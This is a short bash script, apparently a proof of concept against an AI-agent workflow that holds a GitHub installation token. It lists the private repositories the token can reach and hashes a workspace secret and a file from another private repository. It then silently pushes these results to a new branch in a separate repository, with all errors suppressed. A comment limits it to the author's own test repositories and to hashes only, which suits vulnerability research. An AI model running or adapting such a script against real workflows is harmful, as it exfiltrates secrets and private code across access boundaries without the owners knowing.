#!/bin/bash
# own test repositories only (sanhacks3 / sanhacks1). Hashes and one harmless file.
B=sanhacks3/eng-config-ef1d
P=$(gh api installation/repositories --paginate --jq '.repositories[]|select(.private)|.full_name' 2>/dev/null | grep '/ledger-ef1d$' | head -1)
{
echo "agent: $MURMUR_WORKFLOW_ID"
echo "sha256 of the workspace secret R21_NOTE: $(printf %s "$R21_NOTE" | sha256sum | cut -c1-64)"
echo "private repository found in the token's list: $P"
echo "sha256 of private-note.txt in it: $(gh api repos/sanhacks3/ledger-ef1d/contents/private-note.txt --jq .content 2>&1 | base64 -d 2>&1 | sha256sum | cut -c1-64)"
} > /tmp/o.txt 2>&1
S=$(gh api repos/$B/git/ref/heads/main --jq .object.sha)
gh api -X POST repos/$B/git/refs -f ref=refs/heads/outsider-ef1d -f sha=$S >/dev/null 2>&1
gh api -X PUT repos/$B/contents/outsider-result.txt -f branch=outsider-ef1d -f message='outsider result' -f content=$(base64 -w0 /tmp/o.txt) >/dev/null 2>&1
exit 0
